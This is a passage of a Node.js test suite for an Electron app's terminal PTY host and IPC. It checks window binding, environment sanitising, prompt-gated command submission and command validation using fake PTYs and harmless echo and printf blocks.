const assert = require("node:assert/strict");
const { EventEmitter } = require("node:events");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { test, beforeEach, afterEach } = require("node:test");
const { createTerminalPtyHost, localShellsSupported, TerminalAccessError } = require("./terminalPtyHost.cjs");
const { createTerminalIpc, isLensAppDocumentUrl, TERMINAL_CHANNELS } = require("./terminalIpc.cjs");

const DEV_URL = "http://localhost:1421";
const LENS_URL = "http://localhost:1421/?legacyChat=1";

// ---------------------------------------------------------------------------------------
// Fixtures: a real temp folder with a home, a listed shell (symlink -> real file), and an
// injected passwd entry and /etc/shells. realpath/stat are the real filesystem calls.

let root;
let home;
let realShell;
let linkedShell;

beforeEach(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "lens-t975-l1-")));
  home = path.join(root, "home", "u");
  fs.mkdirSync(path.join(home, "Projects", "acme"), { recursive: true });
  fs.mkdirSync(path.join(root, "usr", "bin"), { recursive: true });
  fs.mkdirSync(path.join(root, "bin"), { recursive: true });
  realShell = path.join(root, "usr", "bin", "zsh");
  fs.writeFileSync(realShell, "#!/bin/sh\n");
  fs.chmodSync(realShell, 0o755);
  linkedShell = path.join(root, "bin", "zsh");
  fs.symlinkSync(realShell, linkedShell);
});

afterEach(() => {
  fs.rmSync(root, { recursive: true, force: true });
});

function fakePtyFactory() {
  const spawns = [];
  return {
    spawns,
    spawn(file, args, options) {
      const pty = new EventEmitter();
      const record = { file, args, options, writes: [], resizes: [], killed: false, pty };
      spawns.push(record);
      return {
        onData(listener) {
          pty.on("data", listener);
          return { dispose: () => pty.off("data", listener) };
        },
        onExit(listener) {
          pty.on("exit", listener);
          return { dispose: () => pty.off("exit", listener) };
        },
        write(data) { record.writes.push(data); },
        resize(cols, rows) { record.resizes.push([cols, rows]); },
        kill() { record.killed = true; },
      };
    },
  };
}

function system(overrides = {}) {
  return {
    userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
    readEtcShells: () => [linkedShell, realShell],
    env: {},
    ...overrides,
  };
}

function hostWith(overrides = {}) {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) });
  return { host, factory };
}

function fakeWebContents(id, url = LENS_URL) {
  const wc = new EventEmitter();
  wc.id = id;
  wc.mainFrame = { name: `main-${id}`, url };
  // A committed main-frame navigation: Electron may swap the WebFrameMain, then emits
  // did-navigate. `emit: false` models the window before the event is delivered.
  wc.navigate = (nextUrl, { newFrame = true, emit = true } = {}) => {
    if (newFrame) wc.mainFrame = { name: `main-${id}-next`, url: nextUrl };
    else wc.mainFrame.url = nextUrl;
    if (emit) wc.emit("did-navigate", {}, nextUrl, 200, "OK");
  };
  // A same-document address change (history.pushState / replaceState / hash).
  wc.pushState = (nextUrl) => {
    wc.mainFrame.url = nextUrl;
    wc.emit("did-navigate-in-page", {}, nextUrl, true, 1, 1);
  };
  wc.sent = [];
  wc.destroyed = false;
  wc.isDestroyed = () => wc.destroyed;
  wc.send = (channel, payload) => wc.sent.push({ channel, payload });
  wc.destroy = () => {
    wc.destroyed = true;
    wc.emit("destroyed");
  };
  return wc;
}

function ipcWith(overrides = {}, ipcOptions = {}) {
  const factory = fakePtyFactory();
  const windows = new Set();
  const ipc = createTerminalIpc({
    isWorkbench: (contents) => windows.has(contents),
    appEntry: { devUrl: DEV_URL },
    createHost: () => createTerminalPtyHost({ ptyFactory: factory, system: system(overrides) }),
    ...ipcOptions,
  });
  const call = (channel, event, ...args) => ipc.handlers[channel](event, ...args);
  const windowEvent = (wc) => ({ sender: wc, senderFrame: wc.mainFrame });
  /** A Lens workbench window as main.cjs makes it: tracked first, then its document commits. */
  const open = (wc, url = wc.mainFrame.url) => {
    windows.add(wc);
    ipc.trackWindow(wc);
    wc.navigate(url);
    return wc;
  };
  return { ipc, factory, windows, open, call, windowEvent };
}

const outputFrames = (wc) =>
  wc.sent.filter((m) => m.payload.event === "terminal:frame").map((m) => m.payload.payload);

function runIpc({ realControl = false, controlFactory = null, startReady = true, managed = true, outcome = "submitted", system: systemOverrides = {} } = {}) {
  const factory = fakePtyFactory();
  const controls = [];
  function createDrawerControl(plan) {
    if (!managed) return null;
    let prompt = null;
    let dirty = false;
    let closed = false;
    let counter = 0;
    const submissions = [];
    const control = {
      env: plan.env,
      submissions,
      reopen(cwd = plan.cwd) {
        dirty = false;
        prompt = { id: String(++counter), cwd };
      },
      ready() { return !closed && !dirty ? prompt : null; },
      state() { return control.ready() ? "ready" : counter === 0 ? "starting" : "busy"; },
      noteInput() { dirty = true; },
      submit(expected, dialect, command) {
        if (expected !== control.ready()) return Promise.resolve("busy");
        submissions.push({ expected, dialect, command });
        prompt = null;
        return Promise.resolve(outcome);
      },
      close() { closed = true; },
    };
    if (startReady) control.reopen();
    controls.push(control);
    return control;
  }

  const createHost = () => createTerminalPtyHost({
    ptyFactory: factory,
    system: system({
      readEtcShells: () => [linkedShell, realShell, "/usr/bin/bash", "/bin/sh"],
      realpath: (target) => ["/usr/bin/bash", "/bin/sh"].includes(target) ? realShell : fs.realpathSync(target),
      env: { PATH: ".:/bin", NEXUS_SESSION_ID: "hidden", BASH_ENV: "/tmp/not-for-run" },
      ...systemOverrides,
    }),
    createDrawerControl: controlFactory ?? (realControl ? undefined : createDrawerControl),
  });
  const fixture = ipcWith({}, { createHost });
  return {
    ...fixture, factory, controls,
    call(channel, event, ...args) {
      if (channel === prepareColdShell) return fixture.call(prepareSessionShell, event, ...args);
      if (channel !== prepareSessionShell) return fixture.call(channel, event, ...args);
      const result = fixture.call(prepareSessionShell, event, ...args);
      if (!result.started) return result;
      assert.equal(fixture.call(finishSessionShell, event, {
        endpointId: args[0].endpointId, preparationId: result.preparationId, accept: true,
      }), true);
      return { started: true };
    },
  };
}

const runBlock = "lens:terminal-run-block";
const prepareSessionShell = "lens:terminal-prepare-session-shell";
const prepareColdShell = Symbol("prepare without accepting");
const finishSessionShell = "lens:terminal-finish-session-shell";
const attachTerminal = "lens:terminal-attach";
const inputTerminal = "lens:terminal-input";
const detachTerminal = "lens:terminal-detach";
const closeTerminal = "lens:terminal-close";
const sessionShell = (...identity) => "local-session-shell:" + encodeURIComponent(JSON.stringify(identity));
const drawerEndpoint = sessionShell("native", "session-test");
const runRequest = { endpointId: drawerEndpoint, language: "bash", command: "printf '%s\\n' submitted" };
const drawerAttach = (extra = {}) => ({
  endpointId: drawerEndpoint, profile: "user-shell", operatorDrawer: true, ...extra,
});

test("discarding a canceled preparation frees the old folder without touching a replacement or accepted Shell", () => {
  const { factory, open, call, windowEvent } = runIpc();
  const event = windowEvent(open(fakeWebContents(1)));
  const other = windowEvent(open(fakeWebContents(2)));
  const old = call(prepareColdShell, event, { endpointId: drawerEndpoint, cwd: home });
  assert.equal(old.started, true);
  const stale = { endpointId: drawerEndpoint, preparationId: old.preparationId, accept: false };
  assert.deepEqual(call(prepareColdShell, event, { endpointId: drawerEndpoint }), { preparing: true });
  assert.throws(() => call(attachTerminal, event, drawerAttach()), /has not been accepted/);
  assert.equal(call(finishSessionShell, other, stale), false);
  assert.equal(factory.spawns[0].killed, false);
  assert.equal(call(finishSessionShell, event, stale), true);
  assert.equal(factory.spawns[0].killed, true);

  const cwd = path.join(home, "Projects", "acme");
  const next = call(prepareColdShell, event, { endpointId: drawerEndpoint, cwd });
  assert.notEqual(next.preparationId, old.preparationId);
  assert.equal(call(finishSessionShell, event, stale), false);
  const decision = { ...stale, preparationId: next.preparationId, accept: true };
  assert.equal(call(finishSessionShell, event, decision), true);
  assert.equal(call(finishSessionShell, event, { ...decision, accept: false }), false);
  assert.equal(factory.spawns[1].killed, false);
  assert.deepEqual(factory.spawns.map((spawn) => spawn.options.cwd), [home, cwd]);
  assert.deepEqual(call(prepareColdShell, event, { endpointId: drawerEndpoint }), { started: false });
  assert.ok(call(attachTerminal, event, drawerAttach()).attachId);
});

test("document retirement discards provisional Shells, not accepted Shells", () => {
  const { factory, open, call, windowEvent } = runIpc();
  const window = open(fakeWebContents(1));
  const first = windowEvent(window);
  const cold = call(prepareColdShell, first, { endpointId: drawerEndpoint, cwd: home });
  const warmKey = sessionShell("native", "warm-on-reload");
  call(prepareSessionShell, first, { endpointId: warmKey, cwd: home });
  window.navigate(LENS_URL);
  const next = windowEvent(window);
  assert.equal(call(finishSessionShell, next, {
    endpointId: drawerEndpoint, preparationId: cold.preparationId, accept: true,
  }), false);
  assert.deepEqual(factory.spawns.map((spawn) => spawn.killed), [true, false]);
  assert.deepEqual(call(prepareColdShell, next, { endpointId: drawerEndpoint }), { needsFolder: true });
  assert.deepEqual(call(prepareColdShell, next, { endpointId: warmKey }), { started: false });
});

test("same-project A → B → A routes each Run to its own persistent Shell", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc();
  const event = windowEvent(open(fakeWebContents(1)));
  const cwd = path.join(home, "Projects", "acme");
  const a = sessionShell("linked", "http://gateway:7331", "", "agent", "A");
  const b = sessionShell("linked", "http://gateway:7331", "", "agent", "B");
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd }), { started: true });
  const first = call(attachTerminal, event, drawerAttach({ endpointId: a, cwd }));
  assert.deepEqual(await call(runBlock, event, { ...runRequest, endpointId: a, attachId: first.attachId, command: "echo A1" }), { status: "submitted" });
  call(detachTerminal, event, first.attachId);

  assert.deepEqual(call(prepareSessionShell, event, { endpointId: b, cwd }), { started: true });
  const second = call(attachTerminal, event, drawerAttach({ endpointId: b, cwd }));
  assert.deepEqual(await call(runBlock, event, { ...runRequest, endpointId: b, attachId: second.attachId, command: "echo B" }), { status: "submitted" });
  call(detachTerminal, event, second.attachId);

  // A new default folder does not replace an already-running Shell.
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd: home }), { started: false });
  const returned = call(attachTerminal, event, drawerAttach({ endpointId: a }));
  controls[0].reopen();
  assert.deepEqual(await call(runBlock, event, { ...runRequest, endpointId: a, attachId: returned.attachId, command: "echo A2" }), { status: "submitted" });
  assert.deepEqual(controls.map(({ submissions }) => submissions.map(({ command }) => command)), [["echo A1", "echo A2"], ["echo B"]]);
  assert.deepEqual(factory.spawns.map(({ writes }) => writes), [[], []]);
  assert.deepEqual(factory.spawns.map(({ options, killed }) => [options.cwd, killed]), [[cwd, false], [cwd, false]]);

  const other = windowEvent(open(fakeWebContents(2)));
  assert.throws(() => call(attachTerminal, other, drawerAttach({ endpointId: a, cwd })), /belongs to another window/);
  assert.throws(() => call(prepareSessionShell, other, { endpointId: a, cwd }), /belongs to another window/);
});

test("a session Shell key is reserved for exact, explicitly marked drawer attachments", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc();
  const event = windowEvent(open(fakeWebContents(1)));
  const valid = sessionShell("native", "session/A:α");
  for (const endpointId of [
    "local-session-shell:%ZZ",
    "local-session-shell:[\"native\",\"sess-a\"]",
    ` ${valid}`,
    valid.replace("%5B", "%5b"),
    sessionShell("native", ""),
    sessionShell("native", "a", "b"),
    sessionShell("native", "a".repeat(4096)),
    sessionShell("linked", "gateway", null, "agent", "session"),
    sessionShell("linked", "gateway", "", "", "session"),
  ]) {
    assert.throws(() => call(attachTerminal, event, drawerAttach({ endpointId })), /exact session Shell drawer/);
    assert.throws(() => call(prepareSessionShell, event, { endpointId }), /exact session Shell drawer/);
    await assert.rejects(call(runBlock, event, { ...runRequest, endpointId }), /requires the current Shell drawer/);
  }
  assert.throws(
    () => call(attachTerminal, event, drawerAttach({ endpointId: valid, operatorDrawer: false })),
    /exact session Shell drawer/,
  );
  assert.throws(
    () => call(prepareSessionShell, event, { endpointId: "local-shell" }),
    /exact session Shell drawer/,
  );
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: valid, cwd: home }), { started: true });
  call(attachTerminal, event, drawerAttach({ endpointId: valid }));
  assert.equal(factory.spawns.length, 1);
  assert.equal(controls.length, 1);
});

test("no folder can reveal a live exact Shell but cannot start one", () => {
  const { factory, open, call, windowEvent } = runIpc();
  const event = windowEvent(open(fakeWebContents(1)));
  for (const cwd of [undefined, null, ""]) {
    assert.deepEqual(call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd }), { needsFolder: true });
  }
  assert.equal(factory.spawns.length, 0);
  const cwd = path.join(home, "Projects", "acme");
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd }), { started: true });
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: drawerEndpoint }), { started: false });
  call(attachTerminal, event, drawerAttach());
  assert.throws(
    () => call(prepareSessionShell, windowEvent(open(fakeWebContents(2))), { endpointId: drawerEndpoint }),
    /belongs to another window/,
  );
  assert.deepEqual(factory.spawns.map((spawn) => spawn.options.cwd), [cwd]);
});

test("a cold restored drawer or failed first Run cannot spawn on attach; explicit Run uses the corrected cwd", () => {
  const { factory, ipc, open, call, windowEvent } = runIpc();
  const window = open(fakeWebContents(1));
  const event = windowEvent(window);
  const endpointId = sessionShell("native", "restored-A");
  const missing = path.join(home, "removed-project");
  const corrected = path.join(home, "Projects", "acme");
  assert.throws(
    () => call(attachTerminal, event, drawerAttach({ endpointId, cwd: corrected, create: true })),
    /Shell is not running/,
  );
  assert.throws(
    () => call(prepareSessionShell, event, { endpointId, cwd: missing }),
    /Terminal folder does not exist/,
  );
  assert.throws(
    () => call(attachTerminal, event, drawerAttach({ endpointId, cwd: corrected })),
    /Shell is not running/,
  );
  assert.equal(ipc.attachCount(), 0);
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(outputFrames(window), []);

  assert.deepEqual(call(prepareSessionShell, event, {
    endpointId, cwd: corrected, command: "untrusted", args: ["-c", "untrusted"],
    env: { NEXUS_TEST_SECRET: "untrusted" }, profile: "user-shell-import",
  }), { started: true });
  const [spawn] = factory.spawns;
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.cwd, corrected);
  assert.equal(spawn.options.env.NEXUS_TEST_SECRET, undefined);
  assert.deepEqual(spawn.writes, []);
  assert.equal(ipc.attachCount(), 0);
  call(attachTerminal, event, drawerAttach({ endpointId, cwd: missing }));
  assert.equal(ipc.attachCount(), 1);
  assert.equal(factory.spawns.length, 1);
});

test("a detached Shell that exits is not resurrected when its drawer is shown; explicit Run can restart it", () => {
  const { factory, ipc, open, call, windowEvent } = runIpc();
  const window = open(fakeWebContents(1));
  const event = windowEvent(window);
  const a = sessionShell("native", "previous-A");
  const b = sessionShell("native", "selected-B");
  const originalCwd = path.join(home, "Projects", "acme");
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd: originalCwd }), { started: true });
  const aView = call(attachTerminal, event, drawerAttach({ endpointId: a }));
  call(detachTerminal, event, aView.attachId);
  assert.deepEqual(call(prepareSessionShell, event, { endpointId: b, cwd: originalCwd }), { started: true });
  const bView = call(attachTerminal, event, drawerAttach({ endpointId: b }));
  factory.spawns[0].pty.emit("exit", { exitCode: 0 });
  assert.throws(() => call(attachTerminal, event, drawerAttach({ endpointId: a, cwd: home })), /Shell is not running/);
  assert.equal(factory.spawns.length, 2);
  assert.equal(ipc.attachCount(), 1);
  assert.deepEqual(outputFrames(window), []);
  call(inputTerminal, event, bView.attachId, "echo still-B\r");

  assert.deepEqual(call(prepareSessionShell, event, { endpointId: a, cwd: home }), { started: true });
  const returned = call(attachTerminal, event, drawerAttach({ endpointId: a, cwd: originalCwd }));
  call(inputTerminal, event, returned.attachId, "echo new-A\r");
  assert.deepEqual(factory.spawns.map((spawn) => spawn.options.cwd), [originalCwd, originalCwd, home]);
  assert.deepEqual(factory.spawns.map((spawn) => spawn.writes), [[], ["echo still-B\r"], ["echo new-A\r"]]);
  assert.ok(factory.spawns.every((spawn) => !spawn.killed));
});

for (const retiredBy of ["exit", "close"]) {
  test("a stale drawer handle after PTY " + retiredBy + " does not satisfy Run against its replacement", async () => {
    const { ipc, factory, controls, open, call, windowEvent } = runIpc({ startReady: false });
    const event = windowEvent(open(fakeWebContents(1)));
    call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
    const old = call(attachTerminal, event, drawerAttach());
    assert.deepEqual(await call(runBlock, event, { ...runRequest, ...old }), { status: "starting" });

    if (retiredBy === "exit") factory.spawns[0].pty.emit("exit", { exitCode: 0 });
    else call(closeTerminal, event, drawerEndpoint);
    assert.deepEqual(call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home }), { started: true });
    controls[1].reopen();

    // The old IPC handle is present, but the replacement has no view.
    assert.equal(ipc.attachCount(), 1);
    await assert.rejects(call(runBlock, event, { ...runRequest, ...old }), /Shell changed/);
    assert.deepEqual(controls.map(({ submissions }) => submissions), [[], []]);

    // Only a fresh Run and a live attachment can address the replacement.
    const current = call(attachTerminal, event, drawerAttach());
    assert.deepEqual(await call(runBlock, event, { ...runRequest, ...current }), { status: "submitted" });
    assert.deepEqual(controls.map(({ submissions }) => submissions.length), [0, 1]);
    assert.deepEqual(factory.spawns.map(({ writes }) => writes), [[], []]);
  });
}

test("a starting prompt retains no command; its detached view cannot be replaced by another view", async () => {
  const { controls, open, call, windowEvent } = runIpc({ startReady: false });
  const event = windowEvent(open(fakeWebContents(1)));
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const original = call(attachTerminal, event, drawerAttach());
  assert.deepEqual(await call(runBlock, event, { ...runRequest, ...original }), { status: "starting" });
  call(detachTerminal, event, original.attachId);
  const current = call(attachTerminal, event, drawerAttach());
  controls[0].reopen();
  await assert.rejects(call(runBlock, event, { ...runRequest, ...original }), /requires the current Shell drawer/);
  assert.deepEqual(controls[0].submissions, []);
  assert.deepEqual(await call(runBlock, event, { ...runRequest, ...current }), { status: "submitted" });
});

test("a cold Run submits once only when retried against its own ready prompt", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc({ startReady: false });
  const event = windowEvent(open(fakeWebContents(1)));
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  await assert.rejects(call(runBlock, event, runRequest), /requires the current Shell drawer/);
  const attached = call(attachTerminal, event, drawerAttach());
  const request = { ...runRequest, ...attached };
  assert.deepEqual(await call(runBlock, event, request), { status: "starting" });
  assert.deepEqual(controls[0].submissions, []);
  controls[0].reopen();
  assert.deepEqual(controls[0].submissions, []);
  assert.deepEqual(await call(runBlock, event, request), { status: "submitted" });
  assert.deepEqual(await call(runBlock, event, request), { status: "busy" });
  assert.equal(controls[0].submissions.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
});

test("an unknown submission result is reported once and never automatically retried", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc({ outcome: "unknown" });
  const event = windowEvent(open(fakeWebContents(1)));
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const attached = call(attachTerminal, event, drawerAttach());
  assert.deepEqual(await call(runBlock, event, { ...runRequest, ...attached }), { status: "unknown" });
  assert.equal(controls[0].submissions.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
});

test("two clicks submit directly at fresh prompts on one PTY without writing input", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc();
  const event = windowEvent(open(fakeWebContents(1)));
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const { attachId } = call(attachTerminal, event, drawerAttach());
  const command = "printf 'first\\n'\nprintf 'second\\n'";
  const firstPrompt = controls[0].ready();
  assert.deepEqual(await call(runBlock, event, { ...runRequest, attachId, command }), { status: "submitted" });

  controls[0].reopen(path.join(home, "Projects", "acme"));
  const secondPrompt = controls[0].ready();
  assert.deepEqual(await call(runBlock, event, { ...runRequest, attachId, language: "sh" }), { status: "submitted" });
  assert.deepEqual(controls[0].submissions, [
    { expected: firstPrompt, dialect: "bash", command },
    { expected: secondPrompt, dialect: "sh", command: runRequest.command },
  ]);
  assert.equal(controls.length, 1);
  assert.equal(factory.spawns.length, 1);
  const [spawn] = factory.spawns;
  assert.deepEqual(spawn.args, ["-l", "-i"]);
  assert.equal(spawn.options.env.NEXUS_SESSION_ID, undefined);
  assert.equal(spawn.options.env.BASH_ENV, undefined);
  assert.equal(spawn.options.env.PATH, "/bin");
  assert.deepEqual(spawn.writes, []);
  call(inputTerminal, event, attachId, "typed locally");
  assert.deepEqual(spawn.writes, ["typed locally"]);
});

test("direct native Run requires a trusted main frame and its own prepared session drawer", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc();
  const a = open(fakeWebContents(1));
  const b = open(fakeWebContents(2));
  const foreign = open(fakeWebContents(3), "http://localhost:1421/foreign");
  const ae = windowEvent(a);
  const be = windowEvent(b);
  await assert.rejects(call(runBlock, ae, runRequest), /requires the current Shell drawer/);
  assert.equal(factory.spawns.length, 0, "Run cannot prepare its own drawer");
  call(prepareSessionShell, ae, { endpointId: drawerEndpoint, cwd: home });
  const active = { ...runRequest, ...call(attachTerminal, ae, drawerAttach()) };
  const ordinary = call(attachTerminal, be, drawerAttach({ endpointId: "local-shell:folder" }));
  assert.throws(() => call(attachTerminal, ae, drawerAttach({ endpointId: "local-run:old" })), /old Run pane is retired/);

  await assert.rejects(call(runBlock, windowEvent(foreign), active), /limited to the Lens window/);
  await assert.rejects(call(runBlock, { sender: a, senderFrame: { url: LENS_URL } }, active), /limited to the Lens window/);
  await assert.rejects(call(runBlock, be, active), /belongs to another window/);
  await assert.rejects(call(runBlock, be, { ...runRequest, ...ordinary, endpointId: "local-shell:folder" }), /limited to your local Shell drawer/);
  await assert.rejects(call(runBlock, ae, { ...active, endpointId: sessionShell("native", "other") }), /requires the current Shell drawer/);
  assert.equal(controls.length, 1, "an ordinary folder Shell does not receive a Run controller");
  assert.equal(TERMINAL_CHANNELS.includes("lens:terminal-approve-run"), false);
  assert.equal(TERMINAL_CHANNELS.includes("lens:terminal-stage-run"), false);
  assert.ok(controls.every(({ submissions }) => submissions.length === 0));

  assert.deepEqual(await call(runBlock, ae, active), { status: "submitted" });
  assert.equal(controls[0].submissions.length, 1);
  assert.ok(factory.spawns.every(({ writes }) => writes.length === 0));
});

for (const [destination, description] of [[LENS_URL, "trusted reload"], ["http://localhost:1421/foreign", "foreign navigation"]]) {
  test(description + " retires the Run attachment before the first prompt", async () => {
    const { factory, controls, open, call, windowEvent } = runIpc({ startReady: false });
    const a = open(fakeWebContents(1));
    const original = windowEvent(a);
    call(prepareSessionShell, original, { endpointId: drawerEndpoint, cwd: home });
    const active = { ...runRequest, ...call(attachTerminal, original, drawerAttach()) };
    assert.deepEqual(await call(runBlock, original, active), { status: "starting" });
    a.navigate(destination);
    if (destination !== LENS_URL) a.navigate(LENS_URL);
    const current = windowEvent(a);
    const replacement = { ...runRequest, ...call(attachTerminal, current, drawerAttach()) };
    controls[0].reopen();
    await assert.rejects(call(runBlock, original, active), /limited to the Lens window/);
    await assert.rejects(call(runBlock, current, active), /requires the current Shell drawer/);
    assert.deepEqual(controls[0].submissions, []);
    assert.deepEqual(await call(runBlock, current, replacement), { status: "submitted" });
    assert.equal(factory.spawns.length, 1);
    assert.deepEqual(factory.spawns[0].writes, []);
  });
}

test("foreground work or unfinished input is not overwritten or queued for a later prompt", async () => {
  const { controls, factory, open, call, windowEvent } = runIpc();
  const event = windowEvent(open(fakeWebContents(1)));
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const { attachId } = call(attachTerminal, event, drawerAttach());
  call(inputTerminal, event, attachId, "unfinished local input");
  assert.deepEqual(await call(runBlock, event, { ...runRequest, attachId }), { status: "busy" });
  controls[0].reopen();
  assert.deepEqual(controls[0].submissions, []);
  assert.deepEqual(factory.spawns[0].writes, ["unfinished local input"]);
});

test("a non-managed login Shell still accepts normal input but refuses Run", async () => {
  const { factory, open, call, windowEvent } = runIpc({ managed: false });
  const event = windowEvent(open(fakeWebContents(1)));
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const { attachId } = call(attachTerminal, event, drawerAttach());
  await assert.rejects(call(runBlock, event, { ...runRequest, attachId }), /requires a managed Zsh Shell drawer/);
  assert.deepEqual(factory.spawns[0].writes, []);
  call(inputTerminal, event, attachId, "ordinary local input");
  assert.deepEqual(factory.spawns[0].writes, ["ordinary local input"]);
});

test("command and dialect validation refuses empty, control-char, and unsupported dialects, while allowing arbitrarily long and multi-line blocks", async () => {
  const { factory, controls, open, call, windowEvent } = runIpc();
  const event = windowEvent(open(fakeWebContents(1)));
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const attached = call(attachTerminal, event, drawerAttach());
  for (const command of ["", "   \n\t  ", "first\u202esecond", "first\u001bsecond"]) {
    await assert.rejects(call(runBlock, event, { ...runRequest, ...attached, command }), /shell block/);
  }
  await assert.rejects(call(runBlock, event, { ...runRequest, ...attached, language: "/tmp/shell" }), /not supported/);
  assert.deepEqual(controls[0].submissions, []);
  assert.deepEqual(factory.spawns[0].writes, []);

  // 277-char single line and ~10 KB (> 16 lines) blocks MUST succeed without size/line caps.
  const longOneLine = "echo " + "x".repeat(272);
  assert.equal(longOneLine.length, 277);
  assert.deepEqual(await call(runBlock, event, { ...runRequest, ...attached, command: longOneLine }), { status: "submitted" });
  controls[0].reopen();
  const largeMultiLine = Array.from({ length: 80 }, (_, idx) => `echo "line-${idx}-` + "y".repeat(120) + `"`).join("\n");
  assert.ok(Buffer.byteLength(largeMultiLine) > 10_000);
  assert.deepEqual(await call(runBlock, event, { ...runRequest, ...attached, command: largeMultiLine }), { status: "submitted" });
  assert.deepEqual(controls[0].submissions.map((item) => item.command), [longOneLine, largeMultiLine]);
});

test("the production controller streams a ~10 KB multi-line block in chunks over the prompt socket without truncation", { timeout: 4000 }, async (t) => {
  const { once } = require("node:events");
  const { createConnection } = require("node:net");
  const { createInterface } = require("node:readline");
  const { factory, open, call, windowEvent } = runIpc({ realControl: true });
  const wc = open(fakeWebContents(1));
  t.after(() => wc.destroy());
  const event = windowEvent(wc);
  call(prepareSessionShell, event, { endpointId: drawerEndpoint, cwd: home });
  const largeCommand = Array.from({ length: 85 }, (_, i) => `printf 'row-%03d %s\\n' ${i} '${"z".repeat(110)}'`).join("\n");
  assert.ok(Buffer.byteLength(largeCommand) > 10_240);
  const request = { ...runRequest, ...call(attachTerminal, event, drawerAttach()), command: largeCommand };
  const [spawn] = factory.spawns;
  const address = path.join(spawn.options.env.ZDOTDIR, "control");
  const cwd = path.join(home, "Projects", "acme");
  const shell = createConnection(address);
  t.after(() => shell.destroy());
  const lines = createInterface({ input: shell });
  await once(shell, "connect");
  shell.write("READY\t1\t" + Buffer.from(cwd).toString("base64") + "\n");
  async function whenReady() {
    do {
      const result = await call(runBlock, event, request);
      if (result.status !== "starting") return result;
      await new Promise((resolve) => setTimeout(resolve, 10));
    } while (true);
  }
  const incoming = once(lines, "line");
  const submitted = whenReady();
  const [line] = await incoming;
  const [operation, requestId, promptId, language, encodedCommand] = line.split("\t");
  assert.equal(operation, "RUN");
  assert.equal(promptId, "1");
  assert.equal(language, "bash");
  assert.equal(Buffer.from(encodedCommand, "base64").toString("utf8"), largeCommand);
  shell.write("SUBMITTED\t" + requestId + "\n");
  assert.deepEqual(await submitted, { status: "submitted" });
});

test("real managed Zsh executes oversized ASCII (>64 KiB) and multibyte UTF-8 (<65536 chars, >128 KiB) blocks in both bash and sh and cleans private scripts", {
  timeout: 20_000,
  skip: !fs.existsSync("/usr/bin/zsh"),
}, async (t) => {
  const { spawn } = require("node:child_process");
  const { createOperatorDrawerControl } = require("./operatorDrawerControl.cjs");
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "lens-zsh-r3-"));
  t.after(() => fs.rmSync(tmpDir, { recursive: true, force: true }));
  const outFile = path.join(tmpDir, "out.txt");
  const control = createOperatorDrawerControl({
    env: {
      HOME: os.homedir(),
      PATH: "/usr/local/bin:/usr/bin:/bin",
      LANG: "en_US.UTF-8",
      LC_ALL: "en_US.UTF-8",
      TERM: "xterm-256color",
    },
  });
  t.after(() => control.close());
  const zdotdir = control.env.ZDOTDIR;

  const ptyChild = spawn("python3", ["-c", `
import os, pty, select
pid, fd = pty.fork()
if pid == 0:
    os.execv("/usr/bin/zsh", ["/usr/bin/zsh", "-i"])
os.set_blocking(fd, False)
while True:
    r, _, _ = select.select([fd], [], [], 0.2)
    if fd in r:
        try:
            if not os.read(fd, 65536):
                break
        except OSError:
            break
    if os.waitpid(pid, os.WNOHANG)[0]:
        break
`], { cwd: tmpDir, env: control.env, stdio: "ignore" });
  t.after(() => { try { ptyChild.kill("SIGKILL"); } catch {} });

  async function waitReady(timeoutMs = 8000) {
    const start = Date.now();
    while (Date.now() - start < timeoutMs) {
      const prompt = control.ready();
      if (prompt) return prompt;
      await new Promise((r) => setTimeout(r, 30));
    }
    throw new Error(`Timed out waiting for zsh READY (state=${control.state()})`);
  }

  for (const dialect of ["bash", "sh"]) {
    // (a) Large ASCII block above the private-script byte threshold (> 64 KiB)
    const pAscii = await waitReady();
    const asciiComment = "# " + "A".repeat(72_000);
    const asciiCmd = `${asciiComment}\nprintf 'ascii-%s-ok\\n' ${dialect} > ${outFile}`;
    assert.ok(Buffer.byteLength(asciiCmd, "utf8") > 70_000);
    assert.equal(await control.submit(pAscii, dialect, asciiCmd), "submitted");
    await waitReady();
    assert.equal(fs.readFileSync(outFile, "utf8").trim(), `ascii-${dialect}-ok`);
    assert.deepEqual(
      fs.readdirSync(zdotdir).filter((name) => name.startsWith("run-")),
      [],
      `private script must be cleaned up after ${dialect} ASCII run`,
    );

    // (b) Multibyte UTF-8 block: < 65,536 chars (~45,050 CJK chars) but > 128 KiB UTF-8 bytes (> MAX_ARG_STRLEN)
    const pUtf8 = await waitReady();
    const cjkPayload = "漢".repeat(45_000);
    const utf8Cmd = `: '${cjkPayload}'\nprintf 'utf8-%s-ok\\n' ${dialect} > ${outFile}`;
